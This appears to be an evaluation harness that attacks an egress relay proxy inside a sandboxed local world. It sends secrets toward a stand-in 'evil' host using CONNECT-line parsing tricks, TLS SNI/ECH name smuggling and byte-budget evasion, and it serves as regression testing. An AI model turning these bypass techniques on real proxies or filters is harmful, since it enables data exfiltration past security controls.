"""The relay as an ordinary proxy, without Kubernetes: random cases, four fifths of them attacks.

    python eval/proxy_attacks.py --seed N [--cases N] [--only I] [-v]

The real relay runs in a process of its own, in a small world of made-up names and addresses that all end at servers of ours on this computer. What these servers
received is what counts: a guarded session (it has read a page from outside and private data) may send nothing to a host that nobody listed and 4 KB to an allowed
one. Every attack runs with the protection off as well and counts only if it works there. The honest half uses real programs (curl, git, Python).

Written on 25 December 2026 from the documentation alone, by somebody who had not seen the code or its fixes. No attack got through. It found that a first message
which is no whole ClientHello went on, although the documentation says it is cut. Since then it is a regression test.
"""
import argparse, asyncio, base64, hashlib, http.client, json, os, random, shutil, socket, ssl, struct, subprocess, sys, tempfile, time, urllib.request
from pathlib import Path

REPO = str(Path(__file__).resolve().parents[1])
# A process of its own: the real relay in a small world. The names of table.json lead to made-up addresses, and a connection to a made-up address ends at a port
# of ours on 127.0.0.1. Nothing can reach the network. Every name asked for is kept in dns.log.
LAUNCH = r'''
import json, os, runpy, socket, sys, errno
T, LOG = os.environ["HELD_TABLE"], os.environ["HELD_DNS"]
real_gai, real_connect = socket.getaddrinfo, socket.socket.connect
import ipaddress
known = [None, None]
def table():  # read again only when it was changed: at its start the relay asks for thousands of names, and reading it for each took all its time
    now = os.stat(T); now = now.st_ino, now.st_mtime_ns, now.st_size
    if known[0] != now: known[1] = json.load(open(T)); known[0] = now
    return known[1]
def is_ip(h):
    try: ipaddress.ip_address(h.split("%")[0]); return True
    except ValueError: return False
count = {}
def gai(host, port, family=0, type=0, proto=0, flags=0):
    h = host.decode() if isinstance(host, bytes) else host
    if h is None or is_ip(h) or h == "localhost": return real_gai(host, port, family, type, proto, flags)
    with open(LOG, "a") as f: f.write(repr(h) + "\n")
    try: h.encode("idna") if h else None
    except UnicodeError: raise
    n = h.lower().rstrip(".") if not h.endswith("..") else h
    t = table()["names"]; ips = t.get(n)
    if ips is None:
        for suf, v in t.items():
            if suf.startswith("*.") and n.endswith(suf[1:]): ips = v; break
    if not ips:
        # like the C library: 1.2.3 / 0x7f.1 / 2130706433 are addresses too
        try: ips = [socket.inet_ntoa(socket.inet_aton(n))]
        except OSError: raise socket.gaierror(socket.EAI_NONAME, "nodename nor servname provided")
    if ips and isinstance(ips[0], list):  # a name that changes its address with every question
        i = count.get(n, 0); count[n] = i + 1; ips = ips[min(i, len(ips) - 1)]
    out = []
    for ip in ips:
        fam = socket.AF_INET6 if ":" in ip else socket.AF_INET
        if family in (0, fam): out += real_gai(ip, port, fam, type, proto, 0)
    if not out: raise socket.gaierror(socket.EAI_NONAME, "nodename nor servname provided")
    return out
class Sock(socket.socket): pass
def connect(self, addr):
    if self.family in (socket.AF_INET, socket.AF_INET6):
        t = table()["ips"]; ip = addr[0].split("%")[0]
        key = ip if ip in t else f"{ip}:{addr[1]}"
        if key not in t: raise ConnectionRefusedError(errno.ECONNREFUSED, "not in our world")
        return real_connect(self, ("::1", t[key]) if self.family == socket.AF_INET6 else ("127.0.0.1", t[key]))
    return real_connect(self, addr)
socket.getaddrinfo = gai; socket.socket.connect = connect
if os.environ.get("HELD_CONFIG"):
    import agentflick.relay.config as c
    real = c.load_config
    c.load_config = lambda path=None: real(path or os.environ["HELD_CONFIG"])
sys.argv = ["relay"]
runpy.run_module(os.environ.get("HELD_MODULE", "agentflick.relay.proxy"), run_name="__main__")
'''
W = ''; CURL, GIT = "/usr/bin/curl", "/usr/bin/git"
KEY = lambda a: hashlib.sha256(b"k" + a.encode()).hexdigest()[:40]
ROLES = {  # role: (zone or None, address, bytes of one answer)
 "web": ("untrusted_content", "93.184.2.1", 3000), "crm": ("sensitive_source", "10.9.0.1", 5000), "saas": ("allowed", "93.184.2.3", 200),
 "forum": ("shared_saas", "93.184.2.4", 200), "wr": ("sensitive_write", "10.9.0.5", 200), "note": ("shared_store", "10.9.0.6", 3000),
 "log": ("trusted", "10.9.0.7", 200), "peer": ("agent", "10.9.0.8", 200), "evil": (None, "93.184.9.9", 200), "priv": (None, None, 200),
 "psaas": ("allowed", None, 200), "front": ("allowed", "93.184.2.9", 0), "fweb": ("untrusted_content", "93.184.2.9", 3000), "trap": ("canary", "93.184.9.8", 0), "slow": ("allowed", "93.184.2.13", -1),
 "alias": (None, "10.9.0.1", 0),
 "tweb": ("untrusted_content", "93.184.3.1", 0), "tcrm": ("sensitive_source", "10.9.1.1", 0), "tsaas": ("allowed", "93.184.3.3", 0), "tlog": ("trusted", "10.9.1.7", 0)}
PRIV = ["127.0.0.1", "10.9.0.9", "172.16.3.3", "192.168.7.7", "169.254.169.254", "0.0.0.0", "::1", "::", "fe80::1", "fd00::9", "::ffff:127.0.0.1",
        "::ffff:10.9.0.9", "MIX", "MIX2", "REBIND", "REBIND2"]
MAXK = 400

def rec(t, p): return bytes([t, 3, 3]) + struct.pack(">H", len(p)) + p
def ext(t, b): return struct.pack(">HH", t, len(b)) + b
def sni_ext(names): 
    l = b"".join(bytes([t]) + struct.pack(">H", len(n)) + n for t, n in names)
    return ext(0, struct.pack(">H", len(l)) + l)
def hello(name=None, exts=None, pad=0, rnd=None, extra=b"", tls13=True):
    e = exts if exts is not None else ([sni_ext([(0, name.encode())])] if name is not None else [])
    e = e + [ext(10, b"\0\2\0\x1d"), ext(13, b"\0\4\4\3\x08\x04")] + ([ext(43, b"\2\3\4"), ext(51, b"\0\x24\0\x1d\0\x20" + b"K" * 32)] if tls13 else [])
    if pad: e.append(ext(21, b"\0" * pad))
    e = b"".join(e) + extra
    b = b"\3\3" + (rnd or os.urandom(32)) + b"\x20" + b"I" * 32 + b"\0\2\x13\1" + b"\1\0" + struct.pack(">H", len(e)) + e
    return b"\1" + struct.pack(">I", len(b))[1:] + b
HRR = bytes.fromhex("CF21AD74E59A6111BE1D8C021E65B891C2A211167ABB8C5E079E09E2C8A8339C")
def shello(rnd=None, e=None):
    e = e or ext(43, b"\3\4") + ext(51, b"\0\x1d\0\x20" + b"S" * 32)
    b = b"\3\3" + (rnd or os.urandom(32)) + b"\x20" + b"I" * 32 + b"\x13\1\0" + struct.pack(">H", len(e)) + e
    return b"\2" + struct.pack(">I", len(b))[1:] + b

class Conn:
    def __init__(s, role): s.role, s.data, s.t = role, bytearray(), time.time()
    def records(s):
        d, out = bytes(s.data), []
        while len(d) >= 5:
            n = struct.unpack(">H", d[3:5])[0]; out.append((d[0], d[5:5 + n])); d = d[5 + n:]
        return out
    def hs(s): return b"".join(p for t, p in s.records() if t == 22)
    def post_open(s):
        """Bytes after the opening: what comes before the client's first application record is the opening (up to 2 KB), that record too if it can be a Finished."""
        op = app = 0; first = True
        for t, p in s.records():
            n = len(p) + 5
            if t == 23:
                if first and n <= 133: first = False; continue
                first = False; app += n
            elif first: op += n
            else: app += n
        return app + max(0, op - 2048), op

class World:
    def __init__(s): s.conns, s.ips, s.servers, s.http = [], {}, [], []
    async def start(s):
        s.pki()
        for role, (_, ip, n) in ROLES.items():
            if not ip or ip in s.ips: continue
            s.ips[ip] = await (s.listen_tls(role) if role[0] == "t" and role != "trap" else s.listen(role, n))
        inner = await s.listen("inner", 200); inner6 = await s.listen("inner", 200, "::1")
        for ip in PRIV:
            if ip[0].isalpha() and ip.isupper() or ip == "REBIND2": continue
            s.ips[ip] = inner6 if ":" in ip else inner
        for ip in list(s.ips):  # the same server under its v4-mapped address
            if ":" not in ip: s.ips.setdefault("::ffff:" + ip, None)
        names = {f"*.{r}.test": [v[1]] for r, v in ROLES.items() if v[1]}
        for k in range(MAXK):
            p = PRIV[k % len(PRIV)]
            v = {"MIX": ["93.184.9.9", "10.9.0.9"], "MIX2": ["10.9.0.9", "93.184.9.9"], "REBIND": [["93.184.9.9"], ["10.9.0.9"]],
                 "REBIND2": [["93.184.9.9"], ["93.184.9.9"], ["127.0.0.1"]]}.get(p, [p])
            names[f"k{k}.priv.test"] = names[f"k{k}.psaas.test"] = v
        names["six.tsaas.test"] = ["2606:2800:220:1::5"]; s.ips["2606:2800:220:1::5"] = await s.listen_tls("tsaas", "::1")
        json.dump({"names": names, "ips": {k: v for k, v in s.ips.items() if v}}, open(W + "/table.json", "w"))
    def pki(s):
        os.makedirs(W, exist_ok=True); s.ca = W + "/ca.pem"
        if not os.path.exists(W + "/srv.pem"):
            san = ",".join(f"DNS:*.{r}.test" for r in ROLES if r[0] == "t")
            open(W + "/x.cnf", "w").write(f"[req]\ndistinguished_name=dn\n[dn]\n[ca]\nbasicConstraints=critical,CA:TRUE\nkeyUsage=keyCertSign\nsubjectKeyIdentifier=hash\n[srv]\nsubjectAltName={san}\nextendedKeyUsage=serverAuth\nauthorityKeyIdentifier=keyid\n")
            run = lambda c: subprocess.run(c, shell=True, check=True, capture_output=True, cwd=W)
            run("openssl req -x509 -newkey rsa:2048 -nodes -keyout ca.key -out ca.pem -days 30 -subj /CN=test -config x.cnf -extensions ca")
            run("openssl req -newkey rsa:2048 -nodes -keyout srv.key -out srv.csr -subj /CN=srv -config x.cnf")
            run("openssl x509 -req -in srv.csr -CA ca.pem -CAkey ca.key -CAcreateserial -days 30 -extfile x.cnf -extensions srv -out srv.pem")
        s.ctx = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH); s.ctx.load_cert_chain(W + "/srv.pem", W + "/srv.key")
    async def listen(s, role, n, host="127.0.0.1"):
        async def h(r, w):
            c = Conn(role); s.conns.append(c); hrr = done = False; got = 0
            try:
                while d := await r.read(65536):
                    c.data += d
                    if n < 0: continue  # answers only when the client has finished
                    if len(d) and not done and c.data[:1] == b"\x16" and len(c.data) >= 5:
                        done = True
                        if b"HRRPLEASE" in c.data: w.write(rec(22, shello(HRR, ext(43, b"\3\4") + ext(51, b"\0\x1d")))); hrr = True
                        else: w.write(rec(22, shello()) + rec(20, b"\1") + rec(23, b"e" * 900))
                    apps = sum(1 for t, _ in c.records() if t == 23)
                    while apps > got and n: got += 1; w.write(rec(23, os.urandom(n)))
                if n < 0:
                    for _ in range(40): w.write(rec(23, b"L" * 16000)); await asyncio.sleep(.02)
                    await w.drain()
            except OSError: pass
            w.close()
        sv = await asyncio.start_server(h, host, 0, limit=1 << 20, backlog=512); s.servers.append(sv); return sv.sockets[0].getsockname()[1]
    async def listen_tls(s, role, host="127.0.0.1"):
        async def h(r, w):
            try:
                while True:
                    head = await r.readuntil(b"\r\n\r\n"); lines = head.decode("latin-1").split("\r\n"); m, path, _ = lines[0].split(" ", 2)
                    hd = {a.lower(): b.strip() for a, _, b in (l.partition(":") for l in lines[1:] if l)}
                    if hd.get("expect"): w.write(b"HTTP/1.1 100 Continue\r\n\r\n")
                    if hd.get("upgrade") == "websocket":
                        w.write(b"HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n")
                        while d := await r.read(65536): w.write(d); await w.drain()
                        return
                    if hd.get("transfer-encoding") == "chunked":
                        body = b""
                        while z := int(await r.readline(), 16): body += (await r.readexactly(z + 2))[:-2]
                        await r.readline()
                    else: body = await r.readexactly(int(hd.get("content-length", 0)))
                    s.http.append((role, hd.get("host", ""), m, path, body)); typ = "text/plain"; code = "200 OK"
                    if path.startswith("/n/"): out = blob(int(path[3:]))
                    elif path.startswith("/git/"): code, typ, out = await s.git(m, path, hd, body)
                    else: out = hashlib.sha256(body).hexdigest().encode()
                    w.write(f"HTTP/1.1 {code}\r\nContent-Type: {typ}\r\nContent-Length: {len(out)}\r\n\r\n".encode() + (b"" if m == "HEAD" else out)); await w.drain()
                    if hd.get("connection", "").lower() == "close": break
            except (OSError, asyncio.IncompleteReadError, ValueError): pass
            finally: w.close()
        sv = await asyncio.start_server(h, host, 0, ssl=s.ctx, limit=1 << 22, backlog=512); s.servers.append(sv); return sv.sockets[0].getsockname()[1]
    async def git(s, m, path, hd, body):
        import gzip
        if hd.get("content-encoding") == "gzip": body = gzip.decompress(body)
        p, _, q = path[4:].partition("?")
        env = {"GIT_PROJECT_ROOT": W + "/git", "GIT_HTTP_EXPORT_ALL": "1", "PATH_INFO": p, "QUERY_STRING": q, "REQUEST_METHOD": m, "REMOTE_USER": "t", "REMOTE_ADDR": "x",
               "CONTENT_TYPE": hd.get("content-type", ""), "CONTENT_LENGTH": str(len(body)), "PATH": "/usr/bin:/bin", "HOME": W, "GIT_PROTOCOL": hd.get("git-protocol", "")}
        pr = await asyncio.create_subprocess_exec(GIT, "http-backend", env=env, stdin=-1, stdout=-1, stderr=-3)
        o, _ = await pr.communicate(body); h, _, b = o.partition(b"\r\n\r\n"); hs = dict(l.split(": ", 1) for l in h.decode().split("\r\n") if ": " in l)
        return hs.get("Status", "200 OK"), hs.get("Content-Type", ""), b
def blob(n): return (hashlib.sha256(str(n).encode()).digest() * (n // 32 + 1))[:n]

class Relay:
    def __init__(s, mode, name=None, **env): s.mode, s.dir = mode, W + "/" + (name or mode); s.extra = env
    def files(s, zones=None, edit=None):
        shutil.rmtree(s.dir, ignore_errors=True); os.makedirs(s.dir)
        with socket.socket() as k: k.bind(("127.0.0.1", 0)); s.port = k.getsockname()[1]
        c = open(REPO + "/agentflick/relay/config.yaml").read().replace("  port: 8080", f"  port: {s.port}")
        i = c.index("  unauthenticated: session_by_ip"); j = c.index("# Holding:")
        ag = "".join(f"    {a}{k}:\n      token_sha256: {hashlib.sha256(KEY(a + str(k)).encode()).hexdigest()}\n" + (f"      hosts: [k{k}.peer.test]\n" if a == "b" else "")
                     for k in range(MAXK) for a in "ab")
        c = c[:i] + "  unauthenticated: reject\n  agents:\n" + ag + "\n" + c[j:]
        open(s.dir + "/config.yaml", "w").write(edit(c) if edit else c)
        z = {}
        for r, (zone, _, _) in ROLES.items():
            if zone: z.setdefault(zone, []).extend(f"k{k}.{r}.test" for k in range(MAXK))
        z["allowed"].append("six.tsaas.test")
        open(s.dir + "/zones.yaml", "w").write(zones if zones is not None else json.dumps(z))
    def launch(s):
        s.sock = f"{W}/{os.path.basename(s.dir)[:6]}.s"
        s.env = dict(os.environ, PYTHONPATH=REPO, HELD_MODULE="agentflick.relay.main", HELD_TABLE=W + "/table.json", HELD_DNS=s.dir + "/dns.log", HELD_CONFIG=s.dir + "/config.yaml", RELAY_MODE=s.mode,
                     RELAY_LISTEN_HOSTS="127.0.0.1", RELAY_CTL_SOCKET=s.sock, RELAY_EVENTS_PATH=s.dir + "/ev.jsonl", RELAY_ZONES=s.dir + "/zones.yaml",
                     RELAY_ZONES_STATE=s.dir + "/zs.yaml", RELAY_DENY_PRIVATE_OUTSIDE="true", RELAY_SESSIONS_STATE=s.dir + "/sess.json"); s.env.update(s.extra)
        s.log = open(s.dir + "/log", "a"); s.p = subprocess.Popen([sys.executable, "-c", LAUNCH], env=s.env, stdout=s.log, stderr=s.log)
    async def up(s):
        for _ in range(100):
            if s.p.poll() is not None: return False
            try: socket.create_connection(("127.0.0.1", s.port), 1).close(); return True
            except OSError: await asyncio.sleep(.1)
        return False
    def stop(s): s.p.terminate(); s.p.wait(10)
    def text(s): return open(s.dir + "/log").read()
    async def ctl(s, *a):
        p = await asyncio.create_subprocess_exec(sys.executable, "-m", "agentflick.relay.ctl", *a, env=s.env, stdout=-1, stderr=-1)
        o, e = await p.communicate()
        try: return json.loads(o)
        except ValueError: return {"ok": p.returncode == 0, "out": o.decode() + e.decode()}
    def dns(s): return open(s.dir + "/dns.log").read() if os.path.exists(s.dir + "/dns.log") else ""

class Broken(Exception): pass
class Ctx:
    """One case: its number k, its two agents a<k> and b<k>, its hosts k<k>.<role>.test."""
    def __init__(s, w, relay, k, rng): s.w, s.relay, s.k, s.rng = w, relay, k, rng; s.secret = hashlib.sha256(b"m%d" % k).hexdigest()[:48].encode(); s.start = len(w.conns); s.ws = []
    def h(s, role): return f"k{s.k}.{role}.test"
    def proxy(s, a="a"): return f"http://{a}{s.k}:{KEY(a + str(s.k))}@127.0.0.1:{s.relay.port}"
    def pay(s, n): return (s.secret * (n // 48 + 1))[:n]
    def cred(s, a="a"): return "Proxy-Authorization: Basic " + base64.b64encode(f"{a}{s.k}:{KEY(a + str(s.k))}".encode()).decode() + "\r\n"
    async def send_head(s, raw):
        r, w = await asyncio.open_connection("127.0.0.1", s.relay.port, limit=1 << 22); s.ws.append(w); w.write(raw if isinstance(raw, bytes) else raw.encode("utf-8", "surrogateescape"))
        try: head = await asyncio.wait_for(r.readuntil(b"\r\n\r\n"), 8)
        except (asyncio.IncompleteReadError, TimeoutError, OSError): head = b""
        s.status = (head.split(b"\r\n")[0].decode("latin-1").split(" ") + [""])[1] if head else "-"
        return r, w
    async def dial(s, host, a="a", port=443):
        r, w = await s.send_head(f"CONNECT {host}:{port} HTTP/1.1\r\nHost: {host}:{port}\r\n{s.cred(a)}\r\n")
        return (r, w) if s.status == "200" else None
    async def use(s, role, a="a", host=None, body=100, wait=True, sni=None):
        """Opens a host as a TLS client does, sends one request, waits for its answer. None: refused."""
        host = host or s.h(role); c = await s.dial(host, a)
        if not c: return None
        r, w = c; w.write(rec(22, hello(sni or host.lower().rstrip("."))))
        n = ROLES[role][2]
        try:
            await asyncio.wait_for(r.readuntil(b"e" * 900), 5); w.write(rec(20, b"\1") + rec(23, b"F" * 53)); w.write(rec(23, body if isinstance(body, bytes) else b"q" * body))
            if wait: await asyncio.wait_for(r.readexactly(2 * (n + 5) if n < 1000 else n + 5), 5)
        except (OSError, asyncio.IncompleteReadError, TimeoutError): return False
        return r, w
    async def guard(s, first="web", a="a"):
        for role in ([first, "crm"] if s.k % 3 else [first, "note"] if first != "web" else ["web", "crm"]):
            if not await s.use(role, a): raise Broken(f"{role} not readable ({s.status})")
    async def blast(s, c, body, hello_name):
        if not c: return
        r, w = c
        try:
            w.write(rec(22, hello(hello_name))); await asyncio.sleep(.1); w.write(rec(23, b"F" * 53)); await asyncio.sleep(.05); w.write(rec(23, body)); await w.drain()
        except OSError: pass
    def mine(s, *roles): return [c for c in s.w.conns[s.start:] if (c.role in roles)]
    def got(s, *roles): return sum(len(c.data) for c in s.mine(*roles) if s.secret[:16] in bytes(c.data) or s.secret[:16] in b"".join(p for _, p in c.records()) or f"k{s.k}.".encode() in bytes(c.data))
    def saas(s, role="saas"): return [c.post_open() for c in s.mine(role) if f"k{s.k}.".encode() in bytes(c.data) or s.secret[:16] in bytes(c.data)]

EVIL = ("evil", "inner", "wr")
A = []  # attacks: (name, fn, judge, control)
def bad_evil(c): n = c.got(*EVIL); return n and f"{n} B at a host that may get nothing"
def bad_late(c): n = sum(len(x.data) for x in c.mine(*EVIL) if c.secret[:16] in bytes(x.data)); return n and f"{n} B at a host that may get nothing"
def bad_budget(c):
    p = c.saas(); app, op = sum(x for x, _ in p), sum(x for _, x in p)
    return (app > 4096 and f"{app} B after the opening at an allowed host") or (app + op > 4096 + 16384 and f"{app}+{op} B in all at an allowed host")
def bad_web(c):
    n = sum(len(x.data) for x in c.mine("web") if b"SECOND" in bytes(x.data) or c.secret[:16] in bytes(x.data)); return n and f"{n} B at the page's host"
def attack(name, judge=bad_evil, control="off"): return lambda fn: A.append((name, fn, judge, control)) or fn

FORMS = {
 "plain": "CONNECT {e}:443 HTTP/1.1\r\n", "upper": "CONNECT {E}:443 HTTP/1.1\r\n", "dot": "CONNECT {e}.:443 HTTP/1.1\r\n", "two dots": "CONNECT {e}..:443 HTTP/1.1\r\n", "1.0": "CONNECT {e}:443 HTTP/1.0\r\n",
 "small connect": "connect {e}:443 HTTP/1.1\r\n", "tab": "CONNECT\t{e}:443\tHTTP/1.1\r\n", "spaces": "CONNECT  {e}:443  HTTP/1.1\r\n", "user": "CONNECT {s}@{e}:443 HTTP/1.1\r\n", "user port": "CONNECT {s}:443@{e}:443 HTTP/1.1\r\n",
 "two targets": "CONNECT {s}:443 {e}:443 HTTP/1.1\r\n", "hash": "CONNECT {s}#@{e}:443 HTTP/1.1\r\n", "uri": "CONNECT http://{e}:443/ HTTP/1.1\r\n", "slash": "CONNECT {e}:443/ HTTP/1.1\r\n", "comma": "CONNECT {s}:443,{e}:443 HTTP/1.1\r\n",
 "nul": "CONNECT {e}\0{s}:443 HTTP/1.1\r\n", "nul2": "CONNECT {s}\0.{e}:443 HTTP/1.1\r\n", "pct": "CONNECT {ep}:443 HTTP/1.1\r\n", "brackets": "CONNECT [{e}]:443 HTTP/1.1\r\n", "port 0443": "CONNECT {e}:0443 HTTP/1.1\r\n", "port +": "CONNECT {e}:+443 HTTP/1.1\r\n",
 "port _": "CONNECT {e}:4_4_3 HTTP/1.1\r\n", "arabic port": "CONNECT {e}:٤٤٣ HTTP/1.1\r\n", "two ports": "CONNECT {e}:443:443 HTTP/1.1\r\n", "no port": "CONNECT {e} HTTP/1.1\r\n", "other port": "CONNECT {e}:8443 HTTP/1.1\r\n", "host only in header": "CONNECT :443 HTTP/1.1\r\nHost: {e}:443\r\n",
 "header names other": "CONNECT {e}:443 HTTP/1.1\r\nHost: {s}:443\r\n", "header evil": "CONNECT {s}:443 HTTP/1.1\r\nHost: {e}:443\r\nX-Forwarded-Host: {e}\r\n", "ip": "CONNECT 93.184.9.9:443 HTTP/1.1\r\n", "ip number": "CONNECT 1572342025:443 HTTP/1.1\r\n", "ip hex": "CONNECT 0x5db80909:443 HTTP/1.1\r\n",
 "ip octal": "CONNECT 0135.0270.011.011:443 HTTP/1.1\r\n", "ip short": "CONNECT 93.184.2313:443 HTTP/1.1\r\n", "ip dot": "CONNECT 93.184.9.9.:443 HTTP/1.1\r\n", "mapped": "CONNECT [::ffff:93.184.9.9]:443 HTTP/1.1\r\n", "mapped hex": "CONNECT [::ffff:5db8:909]:443 HTTP/1.1\r\n",
 "wide dot": "CONNECT k{k}。evil。test:443 HTTP/1.1\r\n", "wide letters": "CONNECT ｋ{k}.ｅvil.test:443 HTTP/1.1\r\n", "soft hyphen": "CONNECT k{k}.ev\u00adil.test:443 HTTP/1.1\r\n", "lf": "CONNECT {e}:443 HTTP/1.1\n", "blank first": "\r\nCONNECT {e}:443 HTTP/1.1\r\n", "cr inside": "CONNECT {s}:443\rCONNECT {e}:443 HTTP/1.1\r\n",
 "allowed in front": "CONNECT {s}.{e}:443 HTTP/1.1\r\n", "trusted in front": "CONNECT {t}.{e}:443 HTTP/1.1\r\n", "two requests": "CONNECT {e}:443 HTTP/1.1\r\nContent-Length: 0\r\n", "folded": "CONNECT {e}:443 HTTP/1.1\r\nX: a\r\n b\r\n", "write host": "CONNECT {w}:443 HTTP/1.1\r\n"}
def forms(form):
    async def fn(c):
        await c.guard(); e, s = c.h("evil"), c.h("saas")
        raw = FORMS[form].format(e=e, E=e.upper(), s=s, k=c.k, w=c.h("wr"), t=c.h("log"), ep=e.replace("v", "%76").replace(".", "%2e")) + c.cred() + "\r\n"
        x = await c.send_head(raw); await c.blast(x if c.status == "200" else None, c.pay(1500), c.h("wr") if form == "write host" else e)
    return fn
for f in FORMS: attack("connect line: " + f)(forms(f))

# --- the name in the TLS handshake: a tunnel to an allowed host that asks for another one inside
def openssl_sees(data):
    """The names that a real TLS server (OpenSSL) takes from these bytes."""
    seen = []; x = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH); x.load_cert_chain(W + "/srv.pem", W + "/srv.key"); x.sni_callback = lambda o, n, c: seen.append(n)
    i = ssl.MemoryBIO(); i.write(bytes(data)); o = x.wrap_bio(i, ssl.MemoryBIO(), server_side=True)
    try: o.do_handshake()
    except ssl.SSLError: pass
    return seen
def bad_name(c):
    n = [x for x in c.mine("saas") if c.secret[:16] in bytes(x.data) and (any(m and "evil" in m.lower() for m in openssl_sees(x.data)) or (b"HRRPLEASE" in x.hs() and b"evil" in x.hs()) or b"\xfe\x0d\x00" in x.hs())]
    return n and f"hidden or other name at the server, {len(n[0].data)} B"
def cut(b, ns):
    out = []
    for n in ns: out.append(b[:n]); b = b[n:]
    return [x for x in out + [b] if x]
def names(kind):
    async def fn(c):
        s, e = c.h("saas").encode(), c.h("evil").encode(); R = c.rng; S = lambda *l: sni_ext([(0, x) for x in l]); gap = 0.0
        h = {"other": lambda: hello(e.decode()), "saas+evil": lambda: hello(exts=[S(s, e)]), "evil+saas": lambda: hello(exts=[S(e, s)]), "two fields": lambda: hello(exts=[S(s), S(e)]), "two fields 2": lambda: hello(exts=[S(e), S(s)]),
             "upper": lambda: hello(e.decode().upper()), "dot": lambda: hello(e.decode() + "."), "type 1": lambda: hello(exts=[sni_ext([(1, s), (0, e)])]), "nul": lambda: hello(exts=[S(s + b"\0" + e)]),
             "ech": lambda: hello(exts=[S(s), ext(0xfe0d, b"\0\0\1\0\1\1\0\x20" + b"E" * 32 + b"\0\x40" + b"C" * 64)]), "list too long": lambda: hello(exts=[ext(0, struct.pack(">HBH", len(s) + 3, 0, len(s)) + s + b"\0" + struct.pack(">H", len(e)) + e)]),
             "after hrr": lambda: hello(exts=[S(s), ext(0xaaaa, b"HRRPLEASE")])}.get(kind, lambda: hello(e.decode()))()
        n = lambda: sorted({R.randrange(1, 60) for _ in range(3)})
        w = {"many records": lambda: [rec(22, x) for x in cut(h, n())], "record per byte": lambda: [b"".join(rec(22, h[i:i + 1]) for i in range(len(h)))], "tcp bytes": lambda: [rec(22, h)[i:i + 7] for i in range(0, len(h) + 5, 7)],
             "empty record first": lambda: [rec(22, b""), rec(22, h)], "alert first": lambda: [rec(21, b"\1\0"), rec(22, h)], "ccs first": lambda: [rec(20, b"\1"), rec(22, h)], "good then bad": lambda: [rec(22, hello(s.decode())), rec(22, h)],
             "good and bad in one": lambda: [rec(22, hello(s.decode()) + h)], "bad after data": lambda: [rec(22, hello(s.decode())), rec(23, b"x" * 60), rec(22, h)], "ssl3 record": lambda: [b"\x16\3\0" + rec(22, h)[3:]], "version 9": lambda: [b"\x16\x09\x09" + rec(22, h)[3:]],
             "hello request first": lambda: [rec(22, b"\0\0\0\0" + h)], "as data": lambda: [rec(23, h)], "in plain": lambda: [b"GET / HTTP/1.1\r\nHost: " + e + b"\r\n\r\n"]}.get(kind, lambda: [rec(22, h)])()
        x = await c.dial(s.decode())
        if not x: raise Broken("allowed host refused " + c.status)
        try:
            for p in w: x[1].write(p); await x[1].drain(); await asyncio.sleep(R.choice([.005, .02]) if len(w) > 1 else 0)
            await asyncio.sleep(.2)
            if kind == "after hrr": x[1].write(rec(20, b"\1") + rec(22, hello(e.decode()))); await asyncio.sleep(.1)
            x[1].write(rec(23, b"F" * 53)); await asyncio.sleep(.05); x[1].write(rec(23, c.pay(900))); await x[1].drain()
        except OSError: pass
    return fn
for n in ("other saas+evil evil+saas|two fields|two fields 2|upper|dot|type 1|nul|ech|list too long|after hrr|many records|record per byte|tcp bytes|empty record first|alert first|ccs first|good then bad|"
          "good and bad in one|bad after data|ssl3 record|version 9|hello request first|as data|in plain").replace("other saas+evil evil+saas", "other|saas+evil|evil+saas").split("|"): attack("tls name: " + n, bad_name)(names(n))

# --- the budget of an allowed host
async def opened(c, host, h=None):
    x = await c.dial(host)
    if x: x[1].write(h or rec(22, hello(host))); await asyncio.sleep(.12)
    return x
async def put(x, *recs, gap=0):
    try:
        for r in recs: x[1].write(r); await x[1].drain(); await asyncio.sleep(gap)
    except OSError: pass
def budget(kind, role="saas"):
    async def fn(c):
        await c.guard(); R, h = c.rng, c.h(role)
        if kind == "one": await put(await opened(c, h) or [0, 0], rec(23, b"F" * 53), *[rec(23, c.pay(R.choice([700, 1500, 3000]))) for _ in range(12)]) 
        elif kind == "big record": x = await opened(c, h); await put(x, rec(23, b"F" * 53), rec(23, c.pay(16000)))
        elif kind == "half record": x = await opened(c, h); await put(x, rec(23, b"F" * 53), rec(23, c.pay(16000))[:-1])
        elif kind == "tiny": x = await opened(c, h); await put(x, rec(23, b"F" * 53), *[b"".join(rec(23, c.pay(48)) for _ in range(20)) for _ in range(15)], gap=.02)
        elif kind == "slow": x = await opened(c, h); d = rec(23, b"F" * 53) + b"".join(rec(23, c.pay(480)) for _ in range(14)); await put(x, *[d[i:i + 90] for i in range(0, len(d), 90)], gap=.02)
        elif kind == "many at once":
            xs = [x for x in await asyncio.gather(*[opened(c, h) for _ in range(30)]) if x]; await asyncio.gather(*[put(x, rec(23, b"F" * 53), rec(23, c.pay(R.randrange(300, 2500)))) for x in xs])
        elif kind == "opened before, then many": pass
        elif kind in ("alerts", "ccs", "handshakes", "heartbeat", "type 99"):
            t = {"alerts": 21, "ccs": 20, "handshakes": 22, "heartbeat": 24, "type 99": 99}[kind]
            for first in (True, False):
                x = await opened(c, h)
                if x: await put(x, *([] if first else [rec(23, b"F" * 53)]), *[rec(t, c.pay(960)) for _ in range(9)])
        elif kind == "first data as finished":
            for _ in range(80):
                x = await c.dial(h)
                if not x: break
                x[1].write(rec(22, hello(h))); await asyncio.sleep(.03); await put(x, rec(23, c.pay(96)))
        elif kind == "big first data": await asyncio.gather(*[one(c, h, rec(23, c.pay(1400))) for _ in range(12)])
        elif kind == "openings":
            for _ in range(40):
                x = await c.dial(h)
                if not x: break
                await put(x, rec(22, hello(exts=[sni_ext([(0, h.encode())]), ext(0x3333, c.pay(1500))])))
        elif kind == "early data": await asyncio.gather(*[one(c, h, rec(23, c.pay(1400)), rec(22, hello(exts=[sni_ext([(0, h.encode())]), ext(42, b"")]))) for _ in range(12)])
    async def one(c, h, r, he=None):
        x = await opened(c, h, he); 
        if x: await put(x, r)
    return fn
for b in "one|big record|half record|tiny|slow|many at once|alerts|ccs|handshakes|heartbeat|type 99|first data as finished|big first data|openings|early data".split("|"): attack("budget: " + b, bad_budget)(budget(b))
@attack("budget: opened before the flags", bad_budget)
async def _(c):
    xs = [await opened(c, c.h("saas")) for _ in range(12)]; await c.guard()
    await asyncio.gather(*[put(x, rec(23, b"F" * 53), rec(23, c.pay(1900))) for x in xs if x])
@attack("budget: shared and allowed host together", lambda c: (n := sum(a for a, _ in c.saas() + c.saas("forum"))) > 4096 and f"{n} B")
async def _(c):
    await c.guard(first="forum")
